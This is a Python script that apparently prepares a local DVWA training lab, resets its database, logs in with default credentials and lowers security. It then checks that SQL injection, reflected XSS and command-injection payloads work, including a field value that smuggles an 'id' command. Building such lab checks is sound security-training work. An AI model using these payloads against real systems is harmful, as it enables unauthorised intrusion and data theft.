# -*- coding: utf-8 -*-
"""Setup DVWA (create DB, login admin/password, set security=low) + verify bugs reliable."""
import requests, re, time, urllib.parse as up

BASE = "http://localhost:8080"
S = requests.Session()
S.headers.update({"User-Agent": "lab-test"})

def token(path):
    r = S.get(BASE + path, timeout=15)
    m = re.search(r"name=['\"]user_token['\"]\s+value=['\"]([0-9a-f]+)['\"]", r.text)
    return m.group(1) if m else None, r

# 1) create/reset DB via setup.php
tok, _ = token("/setup.php")
r = S.post(BASE + "/setup.php", data={"create_db": "Create / Reset Database", "user_token": tok or ""}, timeout=30)
print("setup.php ->", r.status_code, "Database has been created" in r.text or "already exists" in r.text)
time.sleep(1)

# 2) login admin/password
tok, _ = token("/login.php")
r = S.post(BASE + "/login.php", data={"username": "admin", "password": "password", "Login": "Login", "user_token": tok or ""},
           timeout=15, allow_redirects=True)
logged = "logout" in r.text.lower() or "welcome" in r.text.lower() or "/index.php" in r.url
print("login ->", r.status_code, "logged_in=", logged)

# 3) set security=low
tok, _ = token("/security.php")
r = S.post(BASE + "/security.php", data={"security": "low", "seclev_submit": "Submit", "user_token": tok or ""}, timeout=15)
print("security low ->", r.status_code)

# ---- verify bugs ----
# SQLi (GET, security low)
u = BASE + "/vulnerabilities/sqli/?id=" + up.quote("1' OR '1'='1") + "&Submit=Submit"
r = S.get(u, timeout=15)
sqli_ok = ("First name" in r.text and "Surname" in r.text) or "admin" in r.text.lower()
print("SQLi low ->", r.status_code, "dumped_rows=", r.text.count("First name:"), "ok=", sqli_ok)

# SQLi error-based
u = BASE + "/vulnerabilities/sqli/?id=" + up.quote("1'") + "&Submit=Submit"
r = S.get(u, timeout=15)
sql_err = bool(re.search(r"SQL syntax|mysql_fetch|You have an error in your SQL", r.text, re.I))
print("SQLi error-sig ->", r.status_code, "sql_error_signature=", sql_err)

# reflected XSS
u = BASE + "/vulnerabilities/xss_r/?name=" + up.quote("<script>alert(1)</script>")
r = S.get(u, timeout=15)
xss_ok = "<script>alert(1)</script>" in r.text
print("XSS reflected ->", r.status_code, "unescaped=", xss_ok)

# command injection
u = BASE + "/vulnerabilities/exec/"
tok, _ = token("/vulnerabilities/exec/")
r = S.post(u, data={"ip": "127.0.0.1;id", "Submit": "Submit", "user_token": tok or ""}, timeout=15)
cmd_ok = bool(re.search(r"uid=\d+.*gid=\d+", r.text))
print("CMD injection ->", r.status_code, "cmd_exec=", cmd_ok)
